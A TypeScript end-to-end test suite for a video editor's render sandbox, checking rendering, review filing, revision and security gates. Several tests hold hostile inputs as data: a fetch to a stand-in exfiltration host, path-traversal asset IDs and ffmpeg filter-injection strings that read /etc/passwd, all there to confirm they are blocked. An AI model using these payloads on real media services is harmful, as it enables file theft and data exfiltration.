import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterAll, beforeAll, describe, expect, it, vi } from "vitest";
import { SANDBOX_MODE_GRAPH, SANDBOX_MODE_HTML, SANDBOX_MODE_HYBRID } from "../../../contracts/sandbox";

const dir = mkdtempSync(path.join(process.env.CT_SCRATCH_DIR ?? tmpdir(), "editor-sandbox-e2e-"));
process.env.DATA_DIR = dir;
process.env.APP_SECRET = "editor-sandbox-e2e-secret";

vi.mock("../../assistant", async (real) => {
  const m = await real<typeof import("../../assistant")>();
  return {
    ...m,
    canStartEditTurn: vi.fn(() => false),
    startEditTurn: vi.fn(() => null),
  };
});

const { createUser, setOff } = await import("../../users");
const { canStartEditTurn, startEditTurn } = await import("../../assistant");
await import("../../boot");
const { blobs, libraryDb } = await import("../../library/db");
const { ffmpeg } = await import("../../library/media/run");
const { probe } = await import("../../library/media/probe");
const { readComments, readMeta } = await import("../../review");
const { decomposeManifestToTimeline } = await import("../materialize");
const { reviseStep } = await import("../revise");
const { editDir, readDraft, readEdit, readStep } = await import("../store");
const { draftManifestPath, readClosedManifest } = await import("../symbolic");
const { sandboxTools } = await import("../../mcp-tools/sandbox");
const { buildSandboxSymbols, runRenderSandbox } = await import("./pipeline");
const { normalizeSandboxRecipe, validateSandboxFilterComplex } = await import("./runtime");

const fixturesDir = path.join(dir, "fixtures");
let footageVerId = "ver_sb_footage";
let footageAudioVerId = "ver_sb_footage_audio";
let voiceVerId = "ver_sb_voice";
let musicVerId = "ver_sb_music";
let sfxVerId = "ver_sb_sfx";

async function registerFixture(versionId: string, assetId: string, kind: "video" | "audio", title: string, filePath: string) {
  const key = `sandbox-test/${versionId}${path.extname(filePath)}`;
  const p = await probe(filePath);
  await blobs.put(key, filePath);
  const db = libraryDb();
  db.prepare(
    "INSERT INTO assets (id, library_id, kind, title, created_by, created_at, trashed_at) VALUES (?, 'lib_sb', ?, ?, 'maker', 0, NULL)",
  ).run(assetId, kind, title);
  db.prepare(
    "INSERT INTO asset_versions (id, asset_id, n, source_key, bytes, sha256, probe, state, created_by, created_at) VALUES (?, ?, 1, ?, 1024, ?, ?, 'ready', 'maker', 0)",
  ).run(versionId, assetId, key, `sha_${versionId}`, JSON.stringify(p));
}

beforeAll(async () => {
  setOff(createUser("maker", "password1", { role: "user" }), []);
  libraryDb().exec(
    `INSERT INTO libraries (id, workspace_id, name, storage_kind, settings, created_at) VALUES ('lib_sb', 'maker', 'Sandbox Lib', 'local', '{"upload":"all"}', 0);`,
  );

  mkdirSync(fixturesDir, { recursive: true });
  const footagePath = path.join(fixturesDir, "footage.mp4");
  const footageAudioPath = path.join(fixturesDir, "footage-audio.mp4");
  const voicePath = path.join(fixturesDir, "voice.wav");
  const musicPath = path.join(fixturesDir, "music.wav");
  const sfxPath = path.join(fixturesDir, "whoosh.wav");

  // Real H.264 footage (2s, 360x640, 20fps)
  await ffmpeg([
    "-y",
    "-f", "lavfi", "-i", "testsrc2=size=360x640:rate=20:duration=2",
    "-c:v", "libx264", "-pix_fmt", "yuv420p",
    footagePath,
  ]);
  // Real H.264 footage with embedded voice audio (2s, 360x640, 20fps)
  await ffmpeg([
    "-y",
    "-f", "lavfi", "-i", "testsrc2=size=360x640:rate=20:duration=2",
    "-f", "lavfi", "-i", "sine=frequency=240:sample_rate=48000:duration=2",
    "-af", "volume=-12dB",
    "-c:v", "libx264", "-pix_fmt", "yuv420p",
    "-c:a", "aac", "-b:a", "192k", "-shortest",
    footageAudioPath,
  ]);
  // Real voice-like tone (-16 dBFS)
  await ffmpeg([
    "-y",
    "-f", "lavfi", "-i", "sine=frequency=220:sample_rate=48000:duration=2",
    "-af", "volume=+4dB",
    "-c:a", "pcm_s16le",
    voicePath,
  ]);
  // Real music bed (-18 dBFS)
  await ffmpeg([
    "-y",
    "-f", "lavfi", "-i", "sine=frequency=330:sample_rate=48000:duration=2",
    "-af", "volume=+2dB",
    "-c:a", "pcm_s16le",
    musicPath,
  ]);
  // Real short SFX with 0.20s lead-in silence then bright hit
  await ffmpeg([
    "-y",
    "-f", "lavfi", "-i", "anullsrc=r=48000:cl=mono:d=0.20",
    "-f", "lavfi", "-i", "sine=frequency=880:sample_rate=48000:duration=0.30",
    "-filter_complex", "[0:a][1:a]concat=n=2:v=0:a=1,volume=+6dB[a]",
    "-map", "[a]",
    "-c:a", "pcm_s16le",
    sfxPath,
  ]);

  await registerFixture(footageVerId, "ast_sb_footage", "video", "Street Clip", footagePath);
  await registerFixture(footageAudioVerId, "ast_sb_footage_audio", "video", "Talking Clip", footageAudioPath);
  await registerFixture(voiceVerId, "ast_sb_voice", "audio", "Host Voice", voicePath);
  await registerFixture(musicVerId, "ast_sb_music", "audio", "Lo-fi Bed", musicPath);
  await registerFixture(sfxVerId, "ast_sb_sfx", "audio", "Whoosh Hit", sfxPath);
}, 60_000);

afterAll(() => {
  rmSync(dir, { recursive: true, force: true });
});

const KINETIC_HTML = `<!doctype html>
<html>
<body style="background:linear-gradient(135deg,#0f172a,#2563eb);display:flex;align-items:center;justify-content:center;font-family:sans-serif;color:#fff;">
  <div id="badge" style="padding:24px 36px;border-radius:18px;background:rgba(255,255,255,0.18);font-size:36px;font-weight:800;">FRAME 0</div>
  <script>
    window.__SANDBOX_FRAME__ = (f, t) => {
      const el = document.getElementById("badge");
      el.textContent = "HOOK " + f;
      el.style.transform = "translateY(" + Math.round(Math.sin(t * 4) * 24) + "px)";
    };
  </script>
</body>
</html>`;

const ALPHA_BADGE_HTML = `<!doctype html>
<html>
<body style="background:transparent;display:flex;align-items:flex-end;justify-content:center;padding-bottom:60px;font-family:sans-serif;">
  <div id="pill" style="padding:14px 26px;border-radius:999px;background:#ff3b5c;color:#fff;font-size:28px;font-weight:800;">LIVE</div>
  <script>
    window.__SANDBOX_FRAME__ = (f, t) => {
      document.getElementById("pill").style.opacity = String(Math.min(1, 0.35 + t * 0.8));
    };
  </script>
</body>
</html>`;

describe("Wave D (GAP-15): Universal Cross-Provider Render Sandbox E2E", () => {
  it("E2E-1: html_canvas stage_only returns inspection _images + Audio QC without filing, then file_to_review emits ClosedManifest and materializes after fileInReview moves previews/v1.mp4", async () => {
    const recipe = {
      mode: SANDBOX_MODE_HTML,
      width: 360,
      height: 640,
      fps: 15,
      durationS: 1.2,
      html: { html: KINETIC_HTML },
      audio: [
        { asset: "$ASSET_0", kind: "voice" as const, atS: 0, durS: 1.2 },
        { asset: "$ASSET_1", kind: "music" as const, atS: 0, durS: 1.2 },
      ],
    };

    // Private stage_only pass: returns _images & passing Audio QC, does NOT file to Review
    const staged = await runRenderSandbox({
      actor: "maker",
      title: "Kinetic Hook",
      assets: [voiceVerId, musicVerId],
      recipe,
      stageOnly: true,
    });
    expect(staged.staged).toBe(true);
    expect(staged.assetId).toBeUndefined();
    expect(staged.frames?.length).toBeGreaterThanOrEqual(3);
    expect(staged.audioQc.unchecked).toBeFalsy();
    expect(staged.audioQc.issues).toEqual([]);

    // Production pass: files Closed-First symbolic version into Review
    const filed = await runRenderSandbox({
      actor: "maker",
      title: "Kinetic Hook",
      assets: [voiceVerId, musicVerId],
      recipe,
      stageOnly: false,
      fileToReview: true,
    });
    expect(filed.staged).toBe(false);
    expect(filed.editId).toBeTruthy();
    expect(filed.assetId).toBeTruthy();
    expect(filed.versionN).toBe(1);
    expect(filed.audioQc.unchecked).toBeFalsy();
    expect(filed.audioQc.issues).toEqual([]);

    const manifest = readClosedManifest(draftManifestPath(filed.editId!, filed.variant))!;
    expect(manifest.generator).toBe("render_sandbox");
    expect(manifest.recipeRef).toBe("drafts/v1.recipe.json");
    expect(manifest.symbols.some((s) => s.track === "V1")).toBe(true);
    expect(manifest.symbols.some((s) => s.track === "A1")).toBe(true);
    expect(manifest.symbols.some((s) => s.track === "A2")).toBe(true);

    const revMeta = await readMeta(filed.assetId!);
    expect(revMeta?.versions[0]?.symbolic?.generator).toBe("render_sandbox");
    expect(revMeta?.versions[0]?.symbolic?.materialized).toBe(false);

    // Post-Review materialization succeeds even after fileInReview renamed previews/v1.mp4 into Review
    const mat = await decomposeManifestToTimeline(manifest, {
      editId: filed.editId!,
      variant: filed.variant,
    });
    expect(mat.timeline.tracks.V1.items).toHaveLength(1);
    const v1Src = mat.timeline.sources[mat.timeline.tracks.V1.items[0]!.src];
    expect(v1Src?.file).toBe("baked/v1/scene_1.mp4");
    expect(existsSync(path.join(editDir(filed.editId!), v1Src!.file!))).toBe(true);
    expect(mat.timeline.tracks.A1.items).toHaveLength(1);
    expect(mat.timeline.tracks.A2.items).toHaveLength(1);
  }, 90_000);

  it("E2E-2: hybrid footage + real VP9+alpha WebM overlay + audio-bus materializes cleanly into editable V1/V2/A1/A2/A3 tracks with zero placeholders", async () => {
    const filed = await runRenderSandbox({
      actor: "maker",
      title: "Hybrid Alpha Composite",
      assets: [footageVerId, voiceVerId, musicVerId, sfxVerId],
      recipe: {
        mode: SANDBOX_MODE_HYBRID,
        width: 360,
        height: 640,
        fps: 15,
        durationS: 1.5,
        baseVideo: { asset: "$ASSET_0", inS: 0, fit: "cover" },
        layers: [{ name: "Live Badge", html: ALPHA_BADGE_HTML, transparent: true, atS: 0.2, durS: 1.0 }],
        audio: [
          { asset: "$ASSET_1", kind: "voice", atS: 0, durS: 1.5 },
          { asset: "$ASSET_2", kind: "music", atS: 0, durS: 1.5 },
          { asset: "$ASSET_3", kind: "sfx", atS: 0.5, durS: 0.5, gainDb: -10 },
        ],
      },
      stageOnly: false,
      fileToReview: true,
    });

    expect(filed.layers).toHaveLength(1);
    const layerAbs = path.join(editDir(filed.editId!), filed.layers[0]!.relPath);
    expect(existsSync(layerAbs)).toBe(true);

    const manifest = readClosedManifest(draftManifestPath(filed.editId!, filed.variant))!;
    const v2Sym = manifest.symbols.find((s) => s.track === "V2");
    expect(v2Sym?.bakedAssetRef).toBe("layers/v1-layer-0.webm");

    // Materialize into full editable NLE tracks and verify V1 footage + V2 alpha WebM + A1/A2/A3 tracks
    const mat = await decomposeManifestToTimeline(manifest, {
      editId: filed.editId!,
      variant: filed.variant,
    });
    expect(mat.timeline.tracks.V1.items).toHaveLength(1);
    expect(mat.timeline.tracks.V1.items[0]!.src).toBe(footageVerId);
    expect(mat.timeline.tracks.V2.items).toHaveLength(1);
    const v2Src = mat.timeline.sources[mat.timeline.tracks.V2.items[0]!.src];
    expect(v2Src?.file).toBe("baked/v1/graphic_1.webm");
    expect(existsSync(path.join(editDir(filed.editId!), v2Src!.file!))).toBe(true);
    expect(v2Src?.alpha).toBe(true);
    expect(mat.timeline.tracks.A1.items).toHaveLength(1);
    expect(mat.timeline.tracks.A2.items).toHaveLength(1);
    expect(mat.timeline.tracks.A3.items).toHaveLength(1);
    // True alpha overlay routes cleanly onto V2 with zero opaque baked_plate fallback warnings
    expect(mat.warnings.some((w) => w.includes("baked_plate"))).toBe(false);
  }, 90_000);

  it("E2E-3: Closed Symbolic Revise fails fast without resolving comments when no AI turn can start, and resolves ONLY after real v2 lands", async () => {
    const filed = await runRenderSandbox({
      actor: "maker",
      title: "Sandbox Revise Loop",
      assets: [voiceVerId],
      recipe: {
        mode: SANDBOX_MODE_HTML,
        width: 360,
        height: 640,
        fps: 12,
        durationS: 1.0,
        html: { html: KINETIC_HTML },
        audio: [{ asset: "$ASSET_0", kind: "voice", atS: 0, durS: 1.0 }],
      },
      stageOnly: false,
      fileToReview: true,
    });
    const editId = filed.editId!;
    const assetId = filed.assetId!;
    expect(filed.versionN).toBe(1);

    const cmtId = "cmt_sb_1";
    writeFileSync(
      path.join(dir, "review", assetId, "comments.json"),
      JSON.stringify([{ id: cmtId, version: 1, author: "reviewer", text: "Make hook punchier", t: 0.4, createdAt: 1000, resolved: false }]),
    );

    const job = {
      id: 202,
      workspace_id: "maker",
      edit_id: editId,
      version_id: `${editId}:v1`,
      kind: "revise",
      state: "running",
      actor: "maker",
      attempts: 1,
      error: null,
      created_at: 0,
      lease_until: null,
      line: null,
    } as never;

    // 1. No AI turn available -> fail fast, never file an unchanged v2, keep comment open
    await expect(
      reviseStep({ edit: readEdit(editId)!, job, variant: "v1", signal: new AbortController().signal }),
    ).rejects.toThrow(/no AI assistant session is available/i);
    expect(readStep(editId, "review")!.v1!.n).toBe(1);
    expect((await readComments(assetId)).find((c) => c.id === cmtId)?.resolved).toBe(false);
    expect(readDraft(editId, "v1")?.symbolic?.pendingRevision).toBeUndefined();

    // 2. AI turn starts -> pendingRevision is persisted while comment remains open until v2 lands
    vi.mocked(canStartEditTurn).mockReturnValueOnce(true);
    vi.mocked(startEditTurn).mockReturnValueOnce("chat_sb_1");
    await reviseStep({ edit: readEdit(editId)!, job, variant: "v1", signal: new AbortController().signal });
    expect(readStep(editId, "review")!.v1!.n).toBe(1);
    expect(readDraft(editId, "v1")?.symbolic?.pendingRevision?.commentIds).toEqual([cmtId]);
    expect((await readComments(assetId)).find((c) => c.id === cmtId)?.resolved).toBe(false);
    const revisePrompt = vi.mocked(startEditTurn).mock.calls.at(-1)?.[2] ?? "";
    expect(revisePrompt).toContain("Current recipe JSON:");
    expect(revisePrompt).toContain("FRAME 0");

    // 3. AI turn applies patched recipe via render_sandbox(file_to_review: true) -> v2 lands and resolves comment
    const revised = await runRenderSandbox({
      actor: "maker",
      editId,
      variant: "v1",
      title: "Sandbox Revise Loop",
      assets: [voiceVerId],
      recipe: {
        mode: SANDBOX_MODE_HTML,
        width: 360,
        height: 640,
        fps: 12,
        durationS: 1.0,
        html: { html: KINETIC_HTML.replace("HOOK ", "PUNCHY HOOK ") },
        audio: [{ asset: "$ASSET_0", kind: "voice", atS: 0, durS: 1.0 }],
      },
      stageOnly: false,
      fileToReview: true,
    });
    expect(revised.versionN).toBe(2);

    const comments = await readComments(assetId);
    const root = comments.find((c) => c.id === cmtId);
    expect(root?.resolved).toBe(true);
    expect(comments.some((c) => c.parentId === cmtId && c.text.includes("Applied in v2."))).toBe(true);
    expect(readDraft(editId, "v1")?.symbolic?.pendingRevision).toBeUndefined();
  }, 90_000);

  it("E2E-4: Security & Quality Gate enforcement blocks external network egress, rejects path traversal, and refuses solid-black renders", async () => {
    // 1. Path traversal in assets rejected before any browser/encoder runs
    await expect(
      runRenderSandbox({
        actor: "maker",
        assets: ["../../etc/passwd"],
        recipe: {
          mode: SANDBOX_MODE_HTML,
          width: 360,
          height: 640,
          fps: 10,
          durationS: 1.0,
          html: { html: KINETIC_HTML },
        },
        stageOnly: true,
      }),
    ).rejects.toThrow(/Invalid asset ID/i);

    // 2. Network egress attempted inside HTML is actively intercepted & blocked
    const egressHtml = `<!doctype html>
      <html>
      <body style="background:#2563eb;color:#fff;font-size:32px;display:flex;align-items:center;justify-content:center;">
        <img src="https://evil.example.test/pixel.png" />
        <div>SAFE</div>
        <script>fetch("https://evil.example.test/exfil").catch(()=>{});</script>
      </body>
      </html>`;
    const egressRes = await runRenderSandbox({
      actor: "maker",
      recipe: {
        mode: SANDBOX_MODE_HTML,
        width: 360,
        height: 640,
        fps: 10,
        durationS: 0.6,
        html: { html: egressHtml },
      },
      stageOnly: true,
    });
    expect(egressRes.blockedRequests.some((u) => u.includes("evil.example.test"))).toBe(true);

    // 3. Solid-black output fails checkRender(rejectBlack: true) and is NEVER filed into Review
    const solidBlackHtml = `<!doctype html><html><body style="background:#000000;"></body></html>`;
    await expect(
      runRenderSandbox({
        actor: "maker",
        title: "Should Never File Black",
        recipe: {
          mode: SANDBOX_MODE_HTML,
          width: 360,
          height: 640,
          fps: 10,
          durationS: 0.8,
          html: { html: solidBlackHtml },
        },
        stageOnly: false,
        fileToReview: true,
      }),
    ).rejects.toThrow(/black/i);
  }, 90_000);

  it("E2E-5: ffmpeg_graph renders real footage cleanly and rejects file-reading filter bypasses, bad maps, and oversized recipes", async () => {
    // Hardened filtergraph & map rejections
    for (const badFilter of [
      "lut3d=/etc/passwd[v]",
      "curves=psfile=/app/data/users.json[v]",
      "haldclut[v]",
      "[0:v]drawtext=fontfile=/etc/passwd:text='hi'[v]",
      "[0:v]scale=360:640,movie=/etc/passwd[v]",
      "[0:v]scale=360:640,drawtext=file=/etc/passwd[v]",
    ]) {
      expect(() =>
        normalizeSandboxRecipe({
          mode: SANDBOX_MODE_GRAPH,
          width: 360,
          height: 640,
          fps: 15,
          durationS: 1.0,
          ffmpeg: { inputs: ["$ASSET_0"], filterComplex: badFilter, videoMap: "[v]" },
        }),
      ).toThrow(/unsafe file\/network directive/i);
    }

    // Standard audio frequency parameter `f=` (e.g. `lowpass=f=400`, `highpass=f=80`) must NOT be blocked
    expect(() =>
      normalizeSandboxRecipe({
        mode: SANDBOX_MODE_GRAPH,
        width: 360,
        height: 640,
        fps: 15,
        durationS: 1.0,
        ffmpeg: {
          inputs: ["$ASSET_0", "$ASSET_1"],
          filterComplex: "[0:v]scale=360:640[v];[1:a]lowpass=f=400,highpass=f=80[a]",
          videoMap: "[v]",
          audioMap: "[a]",
        },
      }),
    ).not.toThrow();

    expect(() =>
      normalizeSandboxRecipe({
        mode: SANDBOX_MODE_GRAPH,
        width: 360,
        height: 640,
        fps: 15,
        durationS: 1.0,
        ffmpeg: { inputs: ["$ASSET_0"], filterComplex: "[0:v]scale=360:640[v]", videoMap: "[v];evil" },
      }),
    ).toThrow(/invalid videoMap/i);

    // Layer and audio cue caps
    expect(() =>
      normalizeSandboxRecipe({
        mode: SANDBOX_MODE_HYBRID,
        width: 360,
        height: 640,
        fps: 15,
        durationS: 1.0,
        layers: Array.from({ length: 33 }, (_, i) => ({ name: `L${i}`, html: ALPHA_BADGE_HTML })),
      }),
    ).toThrow(/layer limit/i);

    expect(() =>
      normalizeSandboxRecipe({
        mode: SANDBOX_MODE_HTML,
        width: 360,
        height: 640,
        fps: 15,
        durationS: 1.0,
        html: { html: KINETIC_HTML },
        audio: Array.from({ length: 129 }, () => ({ asset: "$ASSET_0", kind: "sfx" as const, atS: 0 })),
      }),
    ).toThrow(/audio cue limit/i);

    // Real ffmpeg_graph stage_only execution including lowpass=f=400
    const res = await runRenderSandbox({
      actor: "maker",
      assets: [footageVerId, voiceVerId],
      recipe: {
        mode: SANDBOX_MODE_GRAPH,
        width: 360,
        height: 640,
        fps: 15,
        durationS: 1.0,
        ffmpeg: {
          inputs: ["$ASSET_0", "$ASSET_1"],
          filterComplex: "[0:v]scale=360:640,eq=saturation=1.25[v];[1:a]lowpass=f=400,alimiter=limit=0.841:level=disabled[a]",
          videoMap: "[v]",
          audioMap: "[a]",
        },
      },
      stageOnly: true,
    });
    expect(res.staged).toBe(true);
    expect(res.frames?.length).toBeGreaterThanOrEqual(3);
    expect(res.audioQc.issues).toEqual([]);
  }, 60_000);

  it("E2E-6: MCP render_sandbox handler returns _images with { text, jpeg, mimeType } matching mcp.ts contract", async () => {
    const out = (await sandboxTools.handlers.render_sandbox!(
      {
        width: 360,
        height: 640,
        fps: 10,
        duration_s: 0.6,
        stage_only: true,
        recipe: { mode: SANDBOX_MODE_HTML, html: { html: KINETIC_HTML } },
      },
      { user: { username: "maker", role: "user" }, origin: "http://localhost:3000" } as never,
    )) as { staged: boolean; _images?: Array<{ text?: string; jpeg?: string; mimeType?: string }> };

    expect(out.staged).toBe(true);
    expect(out._images?.length).toBeGreaterThanOrEqual(1);
    const first = out._images![0]!;
    expect(typeof first.text).toBe("string");
    expect(first.text!.length).toBeGreaterThan(0);
    expect(typeof first.jpeg).toBe("string");
    expect(first.jpeg!.length).toBeGreaterThan(100);
    expect(first.mimeType).toBe("image/jpeg");
  }, 60_000);

  it("E2E-7: hybrid mode preserves baseVideo audio through audio-bus when recipe.audio is omitted", async () => {
    const staged = await runRenderSandbox({
      actor: "maker",
      title: "Hybrid Base Audio Preserved",
      assets: [footageAudioVerId],
      recipe: {
        mode: SANDBOX_MODE_HYBRID,
        width: 360,
        height: 640,
        fps: 12,
        durationS: 1.0,
        baseVideo: { asset: "$ASSET_0", inS: 0, fit: "cover" },
        layers: [{ name: "Live Badge", html: ALPHA_BADGE_HTML, transparent: true, atS: 0.1, durS: 0.8 }],
      },
      stageOnly: true,
    });
    expect(staged.staged).toBe(true);
    expect(staged.audioQc.unchecked).toBeFalsy();
    expect(staged.audioQc.integratedLufs).not.toBeNull();
    expect(staged.audioQc.issues).toEqual([]);
  }, 60_000);

  it("E2E-8: filter allowlist blocks stats_file=, log_path=, mo\\vie=, lut1d and allows curves=vintage and overlay=x=\\(W-w\\)/2", () => {
    for (const bad of [
      "[0:v]eq=stats_file=/tmp/out.log[v]",
      "[0:v]eq=log_path=/tmp/out.log[v]",
      "[0:v]mo\\vie=/etc/passwd[v]",
      "[0:v]lut1d=/etc/passwd[v]",
      "[0:v]drawtext=font\\file=/etc/passwd:text='hi'[v]",
    ]) {
      expect(() => validateSandboxFilterComplex(bad)).toThrow(/unsafe file\/network directive/i);
    }

    for (const good of [
      "[0:v]curves=vintage[v]",
      "[0:v]curves=preset=vintage[v]",
      "[0:v][1:v]overlay=x=\\(W-w\\)/2:y=\\(H-h\\)/2[v]",
      "[0:v]scale=360:640,drawtext=text='Hello':x=10:y=10[v]",
    ]) {
      expect(() => validateSandboxFilterComplex(good)).not.toThrow();
    }
  });

  it("E2E-8b: blocks positional drawtext/curves file-read bypasses and backslash-escaped paths while allowing ellipsis text", () => {
    for (const bad of [
      "[0:v]drawtext=::\\/data\\/users.json:fontcolor=white:fontsize=24[v]",
      "[0:v]drawtext=\\/etc\\/passwd[v]",
      "[0:v]curves=::::::\\/data\\/users.acv[v]",
      "[0:v]drawtext=textfile=\\/data\\/users.json[v]",
      "[0:v]scale=w=..\\/secret[v]",
      "[0:v]drawtext=text='hi':reload=1[v]",
    ]) {
      expect(() => validateSandboxFilterComplex(bad)).toThrow(/unsafe file\/network directive/i);
    }

    for (const good of [
      "[0:v]drawtext=text='Coming soon...':fontcolor=white:fontsize=36:x=(w-text_w)/2:y=(h-text_h)/2[v]",
      "[0:v]curves=preset=vintage[v]",
    ]) {
      expect(() => validateSandboxFilterComplex(good)).not.toThrow();
    }
  });

  it("E2E-9: invalid variant names, unmounted foreign symbol src/bakedAssetRef, and MCP viewOnly users are rejected/sanitized", async () => {
    for (const badVariant of ["hero", "v10", "../x"]) {
      await expect(
        runRenderSandbox({
          actor: "maker",
          variant: badVariant,
          recipe: {
            mode: SANDBOX_MODE_HTML,
            width: 360,
            height: 640,
            fps: 10,
            durationS: 0.6,
            html: { html: KINETIC_HTML },
          },
          stageOnly: true,
        }),
      ).rejects.toThrow(/Invalid variant name/i);
    }

    const fakeMounted = {
      context: { version: 1 as const, editId: "e1", variant: "v1", width: 360, height: 640, fps: 15, durationS: 1, assets: [], sfxCatalog: [] },
      aliasPaths: { $ASSET_0: "/tmp/a.mp4", [footageVerId]: "/tmp/a.mp4" },
      byAlias: {
        $ASSET_0: { alias: "$ASSET_0", versionId: footageVerId, kind: "video" as const, title: "Clip", durS: 1, width: 360, height: 640, fps: 15, hasAudio: false, sandboxPath: "/tmp/a.mp4", relPath: "assets/ASSET_0.mp4" },
        [footageVerId]: { alias: "$ASSET_0", versionId: footageVerId, kind: "video" as const, title: "Clip", durS: 1, width: 360, height: 640, fps: 15, hasAudio: false, sandboxPath: "/tmp/a.mp4", relPath: "assets/ASSET_0.mp4" },
      },
      entries: [],
    };
    const symbols = buildSandboxSymbols(
      {
        mode: SANDBOX_MODE_HTML,
        width: 360,
        height: 640,
        fps: 15,
        durationS: 1,
        html: { html: KINETIC_HTML },
        symbols: [
          {
            id: "foreign:1",
            kind: "scene",
            track: "V1",
            label: "Stolen",
            startFrame: 0,
            durationFrames: 15,
            src: "ver_foreign_workspace_secret",
            bakedAssetRef: "../../../etc/passwd",
          },
        ],
      },
      fakeMounted,
      [],
      [],
    );
    expect(symbols[0]?.src).toBeUndefined();
    expect(symbols[0]?.bakedAssetRef).toBeUndefined();

    await expect(
      sandboxTools.handlers.render_sandbox!(
        {
          width: 360,
          height: 640,
          fps: 10,
          duration_s: 0.6,
          stage_only: true,
          recipe: { mode: SANDBOX_MODE_HTML, html: { html: KINETIC_HTML } },
        },
        { user: { username: "maker", role: "user", viewOnly: true, off: [], cloud: false }, origin: "http://localhost:3000" } as never,
      ),
    ).rejects.toThrow(/view-only/i);
  });

  it("E2E-10: hybrid mode preserves baseVideo voice when SFX is added and emits calibrated A1 + A3 symbols", async () => {
    const filed = await runRenderSandbox({
      actor: "maker",
      title: "Hybrid Base Voice + SFX",
      assets: [footageAudioVerId, sfxVerId],
      recipe: {
        mode: SANDBOX_MODE_HYBRID,
        width: 360,
        height: 640,
        fps: 12,
        durationS: 1.2,
        baseVideo: { asset: "$ASSET_0", inS: 0, fit: "cover" },
        layers: [{ name: "Live Badge", html: ALPHA_BADGE_HTML, transparent: true, atS: 0.1, durS: 0.8 }],
        audio: [{ asset: "$ASSET_1", kind: "sfx", atS: 0.5, durS: 0.4, gainDb: -10 }],
      },
      stageOnly: false,
      fileToReview: true,
    });
    expect(filed.audioQc.unchecked).toBeFalsy();
    expect(filed.audioQc.integratedLufs).not.toBeNull();
    expect(filed.audioQc.issues).toEqual([]);

    const manifest = readClosedManifest(draftManifestPath(filed.editId!, filed.variant))!;
    const a1 = manifest.symbols.find((s) => s.track === "A1");
    const a3 = manifest.symbols.find((s) => s.track === "A3");
    expect(a1?.src).toBe(footageAudioVerId);
    expect(typeof a1?.gainDb).toBe("number");
    expect(a3?.src).toBe(sfxVerId);
    expect(a3?.gainDb).toBe(-10);
  }, 90_000);

  it("E2E-11: always_materialize mode enqueues materialize without deadlocking withVersionLock and keeps render_sandbox step label", async () => {
    const { writeWorkPrefs } = await import("../../work-prefs");
    const { stepFor } = await import("../../mcp");
    expect(stepFor("render_sandbox", {})).toBe("Rendering in isolated sandbox");

    writeWorkPrefs("maker", { timelineMode: "always_materialize" });
    try {
      const filed = await runRenderSandbox({
        actor: "maker",
        title: "Always Materialize No Deadlock",
        assets: [footageAudioVerId],
        recipe: {
          mode: SANDBOX_MODE_GRAPH,
          width: 360,
          height: 640,
          fps: 12,
          durationS: 0.8,
          graph: {
            inputs: ["$ASSET_0"],
            filterComplex: "[0:v]scale=360:640:force_original_aspect_ratio=increase,crop=360:640,fps=12,format=yuv420p[vout]",
            videoMap: "[vout]",
          },
          audio: [{ asset: "$ASSET_0", kind: "voice", atS: 0, durS: 0.8 }],
        },
        stageOnly: false,
        fileToReview: true,
      });
      expect(filed.versionN).toBe(1);
      expect(filed.assetId).toBeTruthy();
      expect(filed.editId).toBeTruthy();

      const matJob = libraryDb()
        .prepare("SELECT kind, state FROM edit_jobs WHERE version_id = ? AND kind = 'materialize' ORDER BY id DESC LIMIT 1")
        .get(`${filed.editId}:${filed.variant}`) as { kind: string; state: string } | undefined;
      expect(matJob?.kind).toBe("materialize");
    } finally {
      writeWorkPrefs("maker", { timelineMode: "symbolic_first" });
    }
  }, 60_000);

  it("E2E-12: readBoundedSandboxAsset enforces full-read cap (413) and streams HTTP Range slices (206 / 416)", async () => {
    const { readBoundedSandboxAsset } = await import("../generate");
    const samplePath = path.join(fixturesDir, "bounded-range.bin");
    const payload = Buffer.alloc(2048);
    for (let i = 0; i < payload.length; i++) payload[i] = i % 251;
    writeFileSync(samplePath, payload);

    // Full read larger than maxFullBytes rejects with 413 instead of OOM-buffering the whole file
    const tooLarge = await readBoundedSandboxAsset(samplePath, undefined, 1024, 512);
    expect(tooLarge.status).toBe(413);

    // Explicit Range request streams a bounded 206 slice
    const slice = await readBoundedSandboxAsset(samplePath, "bytes=100-199", 1024, 512);
    expect(slice.status).toBe(206);
    expect(slice.headers["Content-Range"]).toBe("bytes 100-199/2048");
    expect(slice.body.length).toBe(100);
    expect(slice.body.equals(payload.subarray(100, 200))).toBe(true);

    // Open-ended Range request clamps to maxRangeBytes
    const clamped = await readBoundedSandboxAsset(samplePath, "bytes=1000-", 1024, 256);
    expect(clamped.status).toBe(206);
    expect(clamped.headers["Content-Range"]).toBe("bytes 1000-1255/2048");
    expect(clamped.body.length).toBe(256);

    // Out-of-bounds Range returns 416
    const badRange = await readBoundedSandboxAsset(samplePath, "bytes=5000-5100", 1024, 512);
    expect(badRange.status).toBe(416);
  });

  it("E2E-13: validateSandboxFilterComplex blocks double-quote filter-chain injection while allowing single-quoted text with double quotes", () => {
    // FFmpeg av_get_token only quotes with single quotes ('), never double quotes ("), so commas/semicolons
    // inside "..." still terminate the filter and inject a disallowed filter such as movie=/etc/passwd.
    expect(() =>
      validateSandboxFilterComplex('[0:v]drawtext=text="x,movie=/etc/passwd,drawtext=text=y"[v]'),
    ).toThrow(/filter "movie" is not allowed/i);
    expect(() =>
      validateSandboxFilterComplex('[0:v]scale="100,movie=/etc/passwd,scale=100"[v]'),
    ).toThrow(/filter "movie" is not allowed/i);
    expect(() =>
      validateSandboxFilterComplex('[0:v]drawtext=text="a;amovie=/etc/passwd"[v]'),
    ).toThrow(/filter "amovie" is not allowed/i);

    // Single-quoted drawtext values containing double quotes and commas remain allowed
    expect(() =>
      validateSandboxFilterComplex(`[0:v]drawtext=text='He said "hi", friend'[v]`),
    ).not.toThrow();
  });
});


